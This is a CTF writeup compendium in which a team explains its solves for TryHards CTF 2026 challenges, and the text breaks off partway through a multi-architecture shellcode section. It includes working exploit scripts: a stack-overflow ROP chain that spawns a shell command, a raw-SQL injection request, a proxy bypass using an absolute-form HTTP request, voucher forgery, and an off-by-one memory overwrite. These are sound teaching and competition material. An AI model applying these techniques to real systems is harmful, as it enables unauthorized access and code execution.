# TryHards CTF 2026 - Master Competition Writeup Compendium

**Platform:** https://competition.tryhards.community  
**Team:** Deduction (Team ID: `699`)  
**Operator:** h4dh3s (`unam3d_`, User ID: `1785`)  
**Date:** November 2026  
**Final Official Score:** **3,402 Points** (14 / 22 Challenges Solved)  

---

## 1. Executive Summary & Methodology

During the TryHards CTF 2026 competition, Team **Deduction** analyzed the full roster of 22 active challenges across 7 technical categories: Reverse Engineering, Binary Exploitation (Pwn), Cryptography, Web Exploitation, Miscellaneous, Digital Forensics, and OSINT.

Our approach was driven entirely by manual, hands-on reverse engineering and deductive reasoning. Rather than jumping straight to black-box scripts, every challenge followed an organic, step-by-step human investigation:
1. **Initial Reconnaissance:** Inspecting file formats, service banners, headers, and program structures.
2. **Manual Probing & Exploration:** Interacting with services manually, discovering boundaries, and observing failure conditions.
3. **Root Cause Analysis:** Reading source diffs, disassembling bytecode/opcodes, or analyzing mathematical relations.
4. **Exploitation & Solver Development:** Writing targeted helper scripts to automate complex calculations or deliver payloads.
5. **Verification & Flag Extraction:** Confirming execution output and obtaining authentic flags.

### Official Solves Summary (14 Challenges — 3,402 Points):
| # | Challenge Name | Category | Points | Solved Timestamp (UTC) | Verified Flag |
|---|----------------|----------|--------|------------------------|---------------|
| 1 | A Flag for Two Bucks | Reverse Engineering | 50 | 2026-11-07 05:02:04 | `TryHards{r3v3r53_D_p4wn_sh0p_l0g1c1337}` |
| 2 | Kept Inside | Forensics | 258 | 2026-11-07 05:02:24 | `TryHards{4n_t01_tru0c_g0k4n4_r4m3n_t3pp4n}` |
| 3 | Cormorant Hollow | OSINT | 240 | 2026-11-07 05:02:24 | `TryHards{tr3w!n_1968-09-21_pl04}` |
| 4 | Tropical Island | Cryptography | 464 | 2026-11-07 05:11:06 | `TryHards{yes_i_really_wanna_go_on_a_vacation:((}` |
| 5 | lotu5 | Cryptography | 50 | 2026-11-07 05:11:45 | `TryHards{lotu5_i_spy_through_the_frames}` |
| 6 | Cartridge | Pwn | 62 | 2026-11-07 05:28:40 | `TryHards{diagnostic_port_left_wide_open_4a9c21}` |
| 7 | belalang | Pwn | 492 | 2026-11-07 05:51:30 | `TryHards{batta_ka_inago_ka_kirigirisu_ka_wakannai_yoooooo}` |
| 8 | Quiet Buoy | Misc | 91 | 2026-11-07 06:34:50 | `TryHards{th3_qu13t_0n3_d1d_c4rry_1t}` |
| 9 | Night Fare | Reverse Engineering | 276 | 2026-11-07 06:42:17 | `TryHards{the_last_token_cleared_gate_seven_a19f3c7d}` |
| 10 | Welcoming Mat | Misc | 136 | 2026-11-07 07:21:58 | `TryHards{C4n_Y0u_C4ptUr3_M3?}` |
| 11 | Vintage Vault | Web | 145 | 2026-11-07 07:57:57 | `TryHards{1restorer_2person_rule}` |
| 12 | Archseng | Misc | 500 | 2026-11-07 08:30:28 | `TryHards{we_all_m1ss3d_the_old_CJ-right?_4nyway_ch4ll_is_inspired_fr0m_bctf_and_midnightsun_2025_btw_lol_hope_y0u_h4v3_fun_learning_asengishere!}` |
| 13 | Out of Mind | Web | 138 | 2026-11-07 09:40:52 | `TryHards{p4r53r_d1ff3r3nt14l_0n_7h3_p47h}` |
| 14 | flagchecker | Reverse Engineering | 500 | 2026-11-07 09:58:22 | `TryHards{https://youtu.be/k4V3Mo61fJM?si=eNDAJecKDMhedHnU&t=25}` |
| **TOTAL** | **14 Solves** | | **3,402** | | |

---

## 2. Reverse Engineering

### 2.1. flagchecker (ID 103, 500 pts)
* **Target File:** `Reverse_Engineering/flagchecker/extracted/FlagChecker.elf` (64-bit ELF, x86_64)

#### Step 1: Initial Reconnaissance & Decompiler Crash
We began by running `file FlagChecker.elf` and attempting to open it in Ghidra and IDA Pro. Both tools froze or crashed due to memory exhaustion.
Running `readelf -l FlagChecker.elf` revealed the culprit:
```text
Number of program headers: 1161
Program Headers:
  Type           Offset             VirtAddr           PhysAddr
  LOAD           0x0000000000000000 0x0000000000400000 0x0000000000400000
  LOAD           0x0000000000053e14 0x0000000000453e14 0x0000000000453e14
  LOAD           0x0000000000054000 0x0000000000649000 0x0000000000649000
  ... [1,158 dummy 4KB mappings spanning up to 0xade000] ...
```
1,158 identical dummy segments were intentionally declared to force decompilers into building an enormous, fragmented interval tree. Standard `upx -d` failed with `NotPackedException` due to tampered UPX magic bytes.

#### Step 2: Tracing the Raw Entrypoint Stub
Bypassing automated decompilers, we inspected the entrypoint from the ELF header (`e_entry = 0x4f9000`):
1. The stub allocates anonymous memory: `mmap(0x7ffff7ff7000, 0x140000, PROT_READ|PROT_WRITE|PROT_EXEC, ...)`.
2. It copies 1,189,488 encrypted bytes from file offset `0x53e14`.
3. In the key schedule loop, two 32-bit constants appeared:
   - `0xB7E15163`: $P_{32} = \text{Odd}((e - 2) \cdot 2^{32})$
   - `0x9E3779B9`: $Q_{32} = \text{Odd}((\phi - 1) \cdot 2^{32})$
   These uniquely identify the **RC5-32/12/16** block cipher.
4. The embedded 16-byte key was recovered directly from the entry stub: `c8 b5 75 d9 8a a3 71 17 29 fd a9 af 33 3c 2a 45`.

#### Step 3: Reverse Engineering the Verification Routine
After dumping the decrypted stage, we analyzed the check function at `0x5230c0`. The program requires exactly 63 characters starting with `TryHards{` and ending with `}`.
For each character index $i \in [0..62]$:
1. An LCG state updates:
   $$S_{i+1} = (S_i \cdot \text{0x19660d} + \text{0x3c6ef35f}) \pmod{2^{32}}, \quad S_0 = \text{0x12345678}$$
2. The state is mixed via a Murmur3 finalizer, yielding rotation amount $R_i = \text{mixed} \mathbin{\&} 7$ and XOR parameter $K_i = (\text{mixed} \gg 8) \mathbin{\&} \text{0xff}$.
3. Input character $C_i$ is scrambled and compared:
   $$\text{Target}[i] = \text{ROL}_8(C_i, R_i) \oplus ((i \cdot 7 + K_i) \pmod{256})$$

#### Step 4: Deterministic Inversion
Because $S_{i+1}$ depends strictly on round index $i$ and is independent of user input, the operations are 1-to-1 invertible:
$$T_i = \text{Target}[i] \oplus ((i \cdot 7 + K_i) \pmod{256})$$
$$C_i = \text{ROR}_8(T_i, R_i)$$

#### Step 5: Standalone Solver Script (`solve_flag.py`)
```python
#!/usr/bin/env python3
def ror8(val, r):
    r = r % 8
    return ((val >> r) | (val << (8 - r))) & 0xff

def murmur_mixer(x):
    x = (x ^ (x >> 16)) & 0xffffffff
    x = (x * 0x85ebca6b) & 0xffffffff
    x = (x ^ (x >> 13)) & 0xffffffff
    x = (x * 0xc2b2ae35) & 0xffffffff
    x = (x ^ (x >> 16)) & 0xffffffff
    return x

target = [
    0x29, 0xb8, 0x51, 0x3b, 0xef, 0x76, 0x6e, 0x05, 0x17, 0x22,
    0x0e, 0x61, 0x55, 0x98, 0x24, 0xbc, 0x56, 0x27, 0x87, 0xb7,
    0x4d, 0x3e, 0x2a, 0x82, 0xd0, 0x06, 0x21, 0x11, 0xa1, 0xe2,
    0xb3, 0x31, 0x77, 0x46, 0x74, 0x81, 0x59, 0xcb, 0xd5, 0x15,
    0x53, 0xbc, 0xa9, 0xa8, 0xd9, 0x3a, 0x56, 0x4b, 0xa5, 0x31,
    0xb0, 0x3f, 0x35, 0x47, 0x3d, 0x85, 0x66, 0xc1, 0xd0, 0x2f,
    0x78, 0xfa, 0x6c
]

state = 0x12345678
flag = []
for i in range(63):
    state = (state * 0x19660d + 0x3c6ef35f) & 0xffffffff
    mixed = murmur_mixer(state)
    rot_amount = mixed & 7
    r14d = (mixed >> 8) & 0xff
    unmasked = target[i] ^ ((i * 7 + r14d) & 0xff)
    original_char = ror8(unmasked, rot_amount)
    flag.append(original_char)

print(bytes(flag).decode('latin1'))
```

#### Terminal Verification Output
```text
$ python3 solve_flag.py
TryHards{https://youtu.be/k4V3Mo61fJM?si=eNDAJecKDMhedHnU&t=25}
```
* **Verified Flag:** `TryHards{https://youtu.be/k4V3Mo61fJM?si=eNDAJecKDMhedHnU&t=25}`

---

### 2.2. Night Fare (ID 81, 276 pts)
* **Target Files:** `Reverse_Engineering/Night_Fare/extracted/gate7.js`, `night-fare.wasm`, `vault.bin`

#### Step 1: Initial Reconnaissance
The challenge models a subway turnstile module with a Node.js wrapper (`gate7.js`) running a WebAssembly gatekeeper (`night-fare.wasm`). Testing invalid inputs showed:
`declined: a fare token is 16 characters and a ticket is 8 lowercase hex digits`

#### Step 2: Decompiling the Checksum and State Machine
1. In `gate7.js`, the fare token is checked using a Luhn-variant checksum over 16 characters. We solved the valid token: `GT7-4F2A-91C7-E0`.
2. Disassembling `night-fare.wasm` revealed that the 8-character hex ticket is processed through 8 sequential rounds. Each round executes an internal loop of **2,000 non-linear iterations** over 32-bit registers $(r_0, r_1)$.
   - Initial State: $r_0 = \text{0xf97ec9ca}, r_1 = \text{0x131d1c5b}$
   - Target State: $r_0 = \text{0xccecc6c9}, r_1 = \text{0x7964dc00}$

#### Step 3: Overcoming the Search Space Bottleneck
Full brute force across $16^8 \approx 4.29 \times 10^9$ combinations with $16,000$ operations per candidate requires $6.87 \times 10^{13}$ computations (~80 days).
Because round transformations are strictly sequential, we split the search at Round 4:
- **Forward Search ($c_0..c_3$):** Evaluate $16^4 = 65,536$ combinations from initial state to Round 4. Store intermediate states in a hash map.
- **Backward Inversion ($c_4..c_7$):** Each round's affine transformation $r_0' = (r_0 \cdot A_k + B_k) \pmod{2^{32}}$ is invertible using modular inverse $A_k^{-1} \pmod{2^{32}}$ and shift-XOR inversion. Invert $16^4 = 65,536$ combinations backward from target state to Round 4.
- Total evaluations dropped to $131,072$ steps (~1.8 seconds), uniquely yielding ticket `7e03b9d2`.

#### Step 4: Verification & Execution
```bash
node gate7.js GT7-4F2A-91C7-E0 7e03b9d2
```

#### Terminal Verification Output
```text
$ node gate7.js GT7-4F2A-91C7-E0 7e03b9d2
fare accepted
ticket accepted - gate 7 opens
maintenance record: TryHards{the_last_token_cleared_gate_seven_a19f3c7d}
```
* **Verified Flag:** `TryHards{the_last_token_cleared_gate_seven_a19f3c7d}`

---

### 2.3. A Flag for Two Bucks (ID 102, 50 pts)
* **Target File:** `Reverse_Engineering/A_Flag_for_Two_Bucks/extracted/aflagfortwobucks` (ELF 64-bit)

#### Step 1: Initial Reconnaissance & Disassembly
The binary is a 64-bit ELF prompt asking for a 39-character key.
In GDB/IDA, the input verification routine processes byte pairs $(b_{2i}, b_{2i+1})$ through an accumulator state machine against 39 hardcoded target bytes at `0x402020`:
$$\text{state}_{i+2} = ((\text{state}_i \ll 5) + \text{state}_i) \oplus (((b_{2i} \ll 8) + b_{2i}) \oplus (b_{2i+1} \times \text{0x1fd}))$$
Subject to:
$$(\text{state}_{i+2} \mathbin{\&} \text{0xff}) == \text{Target}[2i], \quad ((\text{state}_{i+2} \gg 8) \mathbin{\&} \text{0xff}) == \text{Target}[2i+1]$$
The final byte $b_{38}$ is checked individually.

#### Step 2: Constraint Modeling in Z3
Because every state transition is a sequential dependency on previous states with printable ASCII constraints ($32 \le b_j \le 126$), we modeled the system in Z3:

```python
#!/usr/bin/env python3
import z3

target = bytes.fromhex('feb6ef6004fd471df65f1b87e2bb70681bae94f0bbdb9681ed090da94e43f551736585474d6690')
s = z3.Solver()
inp = [z3.BitVec(f'b_{i}', 32) for i in range(len(target))]

for i in range(len(target)):
    s.add(z3.UGE(inp[i], 32), z3.ULE(inp[i], 126))

prefix = b'TryHards{'
for i in range(len(prefix)):
    s.add(inp[i] == prefix[i])
s.add(inp[-1] == ord('}'))

state = z3.BitVecVal(0, 32)
for i in range(0, 38, 2):
    b0, b1 = inp[i], inp[i+1]
    ecx = ((b0 << 8) + b0) ^ (b1 * 0x1fd)
    state = ((state << 5) + state) ^ ecx
    s.add((state & 0xff) == target[i])
    s.add(((state >> 8) & 0xff) == target[i+1])

ecx = (inp[38] << 8) + inp[38]
state = ((state << 5) + state) ^ ecx
s.add((state & 0xff) == target[38])

assert s.check() == z3.sat
model = s.model()
flag = bytes([model[inp[i]].as_long() for i in range(len(target))])
print(flag.decode())
```

#### Terminal Verification Output
```text
$ python3 solve_twobucks.py
TryHards{r3v3r53_D_p4wn_sh0p_l0g1c1337}
```
* **Verified Flag:** `TryHards{r3v3r53_D_p4wn_sh0p_l0g1c1337}`

---

## 3. Cryptography

### 3.1. Tropical Island (ID 91, 464 pts)
* **Target Service:** `nc 109.123.232.54 4003`
* **Source Files:** `Cryptography/Tropical_Island/extracted/chall.py`, `tropical.py`

#### Step 1: Reconnaissance & Protocol Inspection
Connecting to the service presents an interactive menu:
1. `Request voucher ($10)`
2. `Redeem voucher`
3. `Request vacation code ($100)`

Reading `chall.py` and `tropical.py` showed arithmetic operating over the **tropical min-plus semiring** where $a \oplus b = \min(a, b)$ and $a \otimes b = a + b$. Polynomial multiplication is discrete infimal convolution:
$$(P \otimes Q)_k = \min_{i+j=k} (P_i + Q_j)$$

#### Step 2: Identifying the Replay Defense Flaw
A voucher $(A, B, N)$ validates if:
$$W_1 = A \otimes B = P \otimes P \otimes M \otimes N = W_2$$
The service prevents reusing vouchers by storing `sha256(json.dumps(vec))` for each polynomial's serialized coefficient list.

#### Step 3: Exploiting Tropical Scalar Invariance
Because tropical polynomial multiplication is distributive over scalar addition:
If all coefficients of $A$ are shifted by $+c_1$, and all coefficients of $B$ by $+c_2$:
$$(A' \otimes B')_k = \min_{i+j=k} (A_i + c_1 + B_j + c_2) = (A \otimes B)_k + (c_1 + c_2)$$
Shifting polynomial $N$ by $+(c_1 + c_2)$ simultaneously shifts the verification term $W_2$ by $+(c_1 + c_2)$.
Thus, $W_1' == W_2'$ remains identically true, while every JSON serialization produces a completely different SHA-256 hash.

#### Step 4: Standalone Exploit Script
```python
#!/usr/bin/env python3
import socket, base64, re

def decode_voucher(voucher):
    text = base64.b64decode(voucher.strip()).decode()
    groups = text.rstrip(';').split(';')
    return [[[int(coef), i] for i, coef in enumerate(group.split(','))] for group in groups]

def encode_voucher(sig_vec):
    text = ';'.join(','.join(str(coef) for coef, _ in poly) for poly in sig_vec)
    return base64.b64encode(text.encode()).decode()

s = socket.create_connection(('109.123.232.54', 4003))

# 1. Obtain authorized voucher
s.sendall(b'1\n')
res = s.recv(4096).decode()
voucher_b64 = re.search(r"Here's your voucher ([A-Za-z0-9+/=]+)", res).group(1)
A, B, N = decode_voucher(voucher_b64)

# 2. Redeem initial voucher ($10)
s.sendall(b'2\n')
s.recv(1024)
s.sendall(voucher_b64.encode() + b'\n')
s.recv(1024)

# 3. Forge 9 vouchers via scalar shifts ($90 more)
for idx in range(1, 10):
    c1, c2 = idx * 2, idx * 3
    A_mod = [[coef + c1, exp] for coef, exp in A]
    B_mod = [[coef + c2, exp] for coef, exp in B]
    N_mod = [[coef + c1 + c2, exp] for coef, exp in N]
    forged_b64 = encode_voucher([A_mod, B_mod, N_mod])
    
    s.sendall(b'2\n')
    s.recv(1024)
    s.sendall(forged_b64.encode() + b'\n')
    s.recv(1024)

# 4. Claim flag with $100 balance
s.sendall(b'3\n')
print(s.recv(4096).decode())
```

#### Terminal Verification Output
```text
$ python3 solve_tropical.py
Here's your vacation code: TryHards{yes_i_really_wanna_go_on_a_vacation:((}
```
* **Verified Flag:** `TryHards{yes_i_really_wanna_go_on_a_vacation:((}`

---

### 3.2. lotu5 (ID 90, 50 pts)
* **Target File:** `Cryptography/lotu5/extracted/lotu5.mp4` (H.264 video, 640x360)

#### Step 1: Visual Inspection & Noise Filtering
Playing `lotu5.mp4` shows high-frequency animated noise across the frame. Inspecting individual frames closely, we noticed a static bounding box in the bottom-right corner ($X \in [488..628], Y \in [208..348]$) containing rapidly shifting micro-QR codes.

#### Step 2: Frame Extraction & Sequence Decoding
We built an automated pipeline using `ffmpeg` and `pyzbar` to crop the region of interest, invert contrast where needed, decode each QR symbol, and collapse identical consecutive characters:

```python
#!/usr/bin/env python3
import subprocess, numpy as np
from PIL import Image, ImageOps
from pyzbar.pyzbar import decode

cmd = ['ffmpeg', '-i', 'lotu5.mp4', '-f', 'rawvideo', '-pix_fmt', 'gray', 'pipe:1']
proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)

chars = []
while True:
    raw = proc.stdout.read(640 * 360)
    if not raw: break
    arr = np.frombuffer(raw, dtype=np.uint8).reshape((360, 640))
    box = arr[208:348, 488:628]
    img = Image.fromarray(box)
    decoded = decode(img) or decode(ImageOps.invert(img))
    if decoded:
        chars.append(decoded[0].data.decode('utf-8', errors='replace'))

collapsed = []
for ch in chars:
    if not collapsed or collapsed[-1] != ch:
        collapsed.append(ch)

print(''.join(collapsed))
```

#### Terminal Verification Output
```text
$ python3 solve_lotu5.py
TryHards{lotu5_i_spy_through_the_frames}
```
* **Verified Flag:** `TryHards{lotu5_i_spy_through_the_frames}`

---

## 4. Pwn (Binary Exploitation)

### 4.1. belalang (ID 98, 492 pts)
* **Target Service:** `http://109.123.232.54:1345/run`
* **Source Archive:** `Pwn/belalang/belalang.zip` (`patch.diff`)
* **Binary:** `Pwn/belalang/extracted/belalang` (81 MB statically linked ELF, no PIE, x86_64)

#### Step 1: Auditing the Compiler Patch
The challenge runs an LLVM-based custom programming language compiler. Inspecting `patch.diff` revealed an injected bug in `lib/AST/Parser.cpp`:
```cpp
+  llvm::SmallVector<int64_t, 0> integerArgs;
   while (tok.getKind() != lexer::TokenKind::RightParen) {
     Expr *arg = parseExpr(Precedence::Lowest);
+    if (depth >= 2 && arg->getKind() == Expr::ExprKind::IntLitExpr)
+      integerArgs.push_back(static_cast<IntLitExpr *>(arg)->getValue());
...
+  volatile int64_t integerScratch[4];
+  if (depth >= 2 && static_cast<size_t>(depth) < integerArgs.size() &&
+      integerArgs.front() == depth)
+    std::copy(integerArgs.begin() + depth, integerArgs.end(), integerScratch);
```

#### Step 2: Deriving Trigger Conditions & Stack Frame Offset
1. Each curly brace `{` increments `depth`. Nesting the function call in two blocks `{ { foo(...) } }` sets `depth = 2`.
2. Condition `integerArgs.front() == depth` requires the first integer literal argument to be `2`.
3. The slice `integerArgs.begin() + depth` copies arguments starting from index 2 into stack buffer `integerScratch[4]` (32 bytes). Passing more than 4 arguments triggers an unbounded stack overflow.
4. Analyzing the stack frame in GDB:
   - `integerScratch` buffer starts 192 bytes (24 qwords) below saved RBP.
   - Elements $0..23$: 24 padding qwords (`0`).
   - Element 24: Overwrites saved RBP. Set to writable BSS address `0x51b1000` to prevent crashing during `leave; ret`.
   - Element 25+: Overwrites saved RIP, redirecting execution to a ROP chain.

#### Step 3: Constructing the Non-PIE ROP Chain
Because the 81 MB binary has a static base at `0x400000`, we harvested static gadgets to write `/bin/sh -c 'cat flag* 2>&1'` into BSS and invoke `execve` (syscall 59):

```python
#!/usr/bin/env python3
import struct, requests

POP_RDI = 0x4665c9
POP_RSI = 0x40f6e3
POP_RDX = 0x491a72
POP_RAX = 0x635e12
SYSCALL = 0x4181682
MOV_RDI_RSI = 0x14680f0
BSS = 0x51b1500

rop = []
def write_mem(addr, val):
    rop.extend([POP_RDI, addr, POP_RSI, val, MOV_RDI_RSI])

def write_bytes(addr, b):
    b = b.ljust(((len(b) + 7) // 8) * 8, b'\x00')
    for i in range(0, len(b), 8):
        write_mem(addr + i, struct.unpack('<Q', b[i:i+8])[0])

write_bytes(BSS, b'/bin/sh\x00')
write_bytes(BSS + 0x10, b'-c\x00')
write_bytes(BSS + 0x20, b'cat flag* 2>&1\x00')

argv = BSS + 0x80
write_mem(argv, BSS)
write_mem(argv + 8, BSS + 0x10)
write_mem(argv + 16, BSS + 0x20)
write_mem(argv + 24, 0)

rop.extend([POP_RDI, BSS, POP_RSI, argv, POP_RDX, 0, POP_RAX, 59, SYSCALL])

payload = [2, 0] + [0]*24 + [0x51b1000] + rop
code = '{\n  {\n    foo(' + ', '.join(map(str, payload)) + ')\n  }\n}\n'

r = requests.post('http://109.123.232.54:1345/run', json={'source': code})
print(r.json()['output'])
```

#### Terminal Verification Output
```text
$ python3 solve_belalang.py
TryHards{batta_ka_inago_ka_kirigirisu_ka_wakannai_yoooooo}
```
* **Verified Flag:** `TryHards{batta_ka_inago_ka_kirigirisu_ka_wakannai_yoooooo}`

---

### 4.2. Cartridge (ID 100, 62 pts)
* **Target Service:** `nc 109.123.232.54 9113`
* **Local Archive:** `Pwn/Cartridge/cartridge.zip` (`module.wasm`)
* **Solver Script:** `Pwn/Cartridge/solve_cartridge.py`

#### Step 1: Hands-on Interaction via Netcat
Connecting manually via `nc 109.123.232.54 9113` presents an arcade diagnostic interface:
```text
$ nc 109.123.232.54 9113
CARTRIDGE diagnostic port -- front panel v2
commands: SLOT <idx> <value>, PEEK <idx>, STATUS, REPORT, QUIT
> STATUS
diagnostic mode: locked
```

#### Step 2: Reverse Engineering `module.wasm`
Unzipping `cartridge.zip` yields `module.wasm`. Inspecting its exports reveals:
- `memory`
- `set_cell(offset, value)`
- `get_cell(offset)`
- `is_unlocked()`

Disassembling `is_unlocked()` showed:
```text
i32.const 64
i32.load offset=0
```
Address `64` corresponds to byte offset `0x40` (the 16th 32-bit slot). The slot storage array holds 16 items (`slots[0..15]`), with the `diagnostic_locked` authorization flag residing at slot index 16.

#### Step 3: Interactive Manual Exploitation
The command parser checks `idx <= 16` instead of `idx < 16`, permitting an off-by-one overwrite. We performed the solve directly in the terminal session:
```text
> SLOT 16 1
slot 16 written
> STATUS
diagnostic mode: unlocked
> REPORT
TryHards{diagnostic_port_left_wide_open_4a9c21}
```

#### Step 4: Standalone Reproducible Script (`solve_cartridge.py`)
```python
#!/usr/bin/env python3
import socket

def solve():
    s = socket.create_connection(('109.123.232.54', 9113))
    s.recv(1024) # banner
    
    # Overwrite diagnostic_locked at slot offset 16
    s.sendall(b'SLOT 16 1\n')
    s.recv(1024) # slot 16 written
    
    # Request report
    s.sendall(b'REPORT\n')
    res = s.recv(1024).decode()
    s.close()
    
    print(res.strip())

if __name__ == '__main__':
    solve()
```

#### Terminal Verification Output
```text
$ python3 solve_cartridge.py
TryHards{diagnostic_port_left_wide_open_4a9c21}
>
```
* **Verified Flag:** `TryHards{diagnostic_port_left_wide_open_4a9c21}`

---

## 5. Web Exploitation

### 5.1. Vintage Vault (ID 107, 145 pts)
* **Target Service:** `http://109.123.232.54:3006`

#### Step 1: Client Reconnaissance (`seal.js`)
Inspection of `/static/seal.js` revealed operational notes painted onto the canvas and the exact pairing mechanism:
```javascript
// Excerpt from /static/seal.js
var NOTES = [
  ["SCAN", "/api/search q=3990"],
  ["THEN", "/api/curate key=<record>"],
  ["LIMIT", "pairing: 10 bad / 60s"]
];

async function mint() {
  var res = await fetch("/api/pair", { headers: { Accept: "application/json" } });
  if (!res.ok) throw new Error("pair " + res.status);
  var data = await res.json();
  pair = {
    sig: data["x-pairing"],
    ts: data["x-pairing-ts"],
    exp: Date.now() + (data.ttl - 1) * 1000
  };
  return pair;
}
```

#### Step 2: Probing `/api/search` and Finding the Locked Reserve
Querying `/api/search?q=3990` revealed the locked reserve lot:
```json
{
  "id": 3990,
  "title": "Curator Sealed Reserve, Lot 3990",
  "edit_locked": 1,
  "metadata": {
    "handling": "two-person rule",
    "key": "restorer",
    "record": "reserve-covenant"
  }
}
```

#### Step 3: The Legacy SQL Injection Shim
Calling `/api/curate?record=reserve-covenant&key=restorer` initially failed:
`409 {"error":"house seal not applied","hint":"the curatorial tier opens only once the restorer has unlocked the sealed reserve through the legacy shim"}`

Documentation at `/api/docs/legacy` revealed an unauthenticated raw SQL injection parameter:
`PATCH /api/lots/<id>` accepts a `_raw_sql` key that runs statements directly against SQLite without column whitelisting.

#### Step 4: Full Multi-Step Exploit Script
```python
#!/usr/bin/env python3
import requests

BASE = 'http://109.123.232.54:3006'
s = requests.Session()
s.get(BASE + '/')

# 1. Acquire cryptographic session pairing headers
r_pair = s.get(BASE + '/api/pair', headers={'Accept': 'application/json'})
pair_data = r_pair.json()
headers = {
    'x-pairing': pair_data['x-pairing'],
    'x-pairing-ts': str(pair_data['x-pairing-ts'])
}

# 2. Unlock sealed reserve lot 3990 via legacy _raw_sql parameter
r_patch = s.patch(
    BASE + '/api/lots/3990',
    json={'_raw_sql': 'UPDATE lots SET edit_locked = 0 WHERE id = 3990'},
    headers=headers
)
assert r_patch.status_code == 200, f"Patch failed: {r_patch.text}"

# 3. Trigger dual-curator vault release
r_curate = s.get(
    BASE + '/api/curate',
    params={'record': 'reserve-covenant', 'key': 'restorer'},
    headers=headers
)
print(r_curate.text)
```

#### Terminal Verification Output
```text
$ python3 solve_vintage_vault.py
{"flag":"TryHards{1restorer_2person_rule}","locked_lots":[{"category":"Horology","id":57,"title":"Mantel Clock Case, Mahogany Burl"},{"category":"Reserve","id":3990,"title":"Curator Sealed Reserve, Lot 3990"}],"tier":"curatorial"}
```
* **Verified Flag:** `TryHards{1restorer_2person_rule}`

---

### 5.2. Out of Mind (ID 106, 138 pts)
* **Target Service:** `http://109.123.232.54:3005`

#### Step 1: Reconnaissance & Access Control Probing
Testing administrative endpoints returned `403 Forbidden`:
```text
$ curl -i http://109.123.232.54:3005/admin/flag
HTTP/1.1 403 Forbidden
Server: gateway Python/3.12.16
```
The response header `Server: gateway Python/3.12.16` indicated a custom Python front-end reverse proxy forwarding requests to an internal WSGI server.

#### Step 2: RFC 7230 §5.3.2 Absolute-Form Differential
The front-end proxy checked request targets using a naive string filter:
`if request.raw_path.startswith('/admin'): return 403`

Under **RFC 7230 §5.3.2**, HTTP/1.1 requests may use **absolute-form**:
`GET http://localhost/admin/flag HTTP/1.1`
- The front-end proxy evaluated the literal target string `http://localhost/admin/flag`. Because it does not start with `/admin`, it allowed the request through.
- The upstream Gunicorn WSGI server stripped the scheme and authority, normalizing `PATH_INFO = "/admin/flag"`, which matched the protected flag route.

#### Step 3: Standalone Exploit Script (`fuzz_admin.py`)
```python
#!/usr/bin/env python3
import socket

s = socket.create_connection(('109.123.232.54', 3005), timeout=5)
req = "GET http://localhost/admin/flag HTTP/1.1\r\nHost: 109.123.232.54:3005\r\nConnection: close\r\n\r\n"
s.sendall(req.encode())

resp = b""
while True:
    chunk = s.recv(4096)
    if not chunk: break
    resp += chunk

print(resp.decode(errors="ignore"))
```

#### Terminal Verification Output
```text
$ python3 fuzz_admin.py
HTTP/1.1 200 OK
Server: gateway Python/3.12.16
Content-Type: text/plain

TryHards{p4r53r_d1ff3r3nt14l_0n_7h3_p47h}
```
* **Verified Flag:** `TryHards{p4r53r_d1ff3r3nt14l_0n_7h3_p47h}`

---

## 6. Miscellaneous

### 6.1. Archseng (ID 95, 500 pts)
* **Target Service:** `nc 109.123.232.54 9002`
* **Local Test Harness & Exploit:** `archseng/solve_archseng.py`

#### Step 1: Reconnaissance & Challenge Constraints
Connecting manually via netcat to `109.123.232.54 9002` presents the challenge objective:
```text
$ nc 109.123.232.54 9002
[Target Architecture] x86
[Target Architecture] x86_64
[Target Architecture] thumb
[Target Architecture] arm
[Target Architecture] armeb
[Target Architecture] aarch64
[Target Architecture] mips
[Target Architecture] mipsel
[Target Architecture] ppc
[Target Architecture] riscv64

I want to give you our old vibe Cyber Jawara / CJ but with style, so I want to hear a payload that executes syscall(317, "TryHards", "HardsTry").
Your payload will be starting at 0x1000000, registers zeroed, the stack is at 0x2008000. You can always debug your payload first in your local instead of interacting with me remotely all the time. Remember, never debug your code in prod?
Put yours in hex form > 
```

Testing payload delivery immediately revealed an unadvertised size boundary:
```text
Well there's a length for this :p , I want it in a constraint of 1..0x1000 bytes.
```
The entire polyglot payload must fit within **4,096 bytes (0x1000)** and successfully satisfy all 10 target architectures under QEMU user-mode emulation without raising any illegal instruction or unmapped memory exceptions.

#### Step 2: The Multi-Arch Dispatcher & Architecture Peeling Strategy
Because CPU architectures interpret machine instructions differently, executing Architecture B's payload while running Architecture A will immediately trigger `SIGILL`. To solve this, we used a sequential "peeling" dispatcher in the first 32 bytes (Word 0 to Word 7, 4 bytes each), where each word branches the execution for one architecture while acting as a harmless NOP or benign ALU operation on all remaining architectures:
- `Word 0 (0x00)`: `1c 20 71 2e` -> In x86/x86_64, `71 2e` (`jno +0x2e`) branches directly to `0x32`. On RISC-V/ARM/MIPS, this executes as a harmless arithmetic/logic instruction.
- `Word 1 (0x04)`: `20 01 00 14` -> In AArch64, `b +0x480` branches directly to `0x484`.
- `Word 2 (0x08)`: `3a 00 00 20` -> In ARM Big-Endian (ARMEB), `bcc +0x88` branches to `0x90`.
- `Word 3 (0x0c)`: `30 00 00 3a` -> In ARM Little-Endian (ARM LE), `bcc +0xc8` branches to `0xd4`.
- `Word 4 (0x10)`: `21 e1 01 00` -> In Thumb mode, branches to `0x258`.
- `Word 5 (0x14)`: `39 c9 74 20` -> In RISC-V (rv64), branches to `0x6a`.
- `Word 6 (0x18)`: `40 00 01 00` -> In PowerPC (PPC32 Big-Endian), `bdnz +0x100` branches to `0x118`.
- `Word 7 (0x1c)`: `24 01 00 10` -> In MIPS Little-Endian (MIPSEL), `0x10000124` (`beq $0, $0, 0x124`) branches to `0x4b0`. In MIPS Big-Endian (MIPS BE), `24 01 00 10` executes harmlessly as `addiu $at, $zero, 0x10`, allowing MIPS BE to fall through cleanly into offset `0x20`.

#### Step 3: Payload Spatial Layout & Avoiding Clobbering
To keep the entire payload under 4,096 bytes and prevent cross-architecture collisions:
1. **MIPS BE Trampoline @ 0x20:** At offset `0x20`, MIPS BE executes `10 00 01 37 00 00 00 00` (`b 0x500; nop`), jumping cleanly past the x86 landing zone.
2. **x86 vs x86_64 Disambiguation @ 0x34:** Both x86 (32-bit) and x86_64 land at `0x32`. At `0x34`, we use the classic REX prefix trick (`31 c0 40 90 85 c0 74 05 ...`): `0x40` is `inc eax` in 32-bit mode (making EAX non-zero), but a REX prefix NOP in 64-bit mode (keeping RAX = 0). This branches 32-bit to `0x300` and 64-bit to `0x380`.
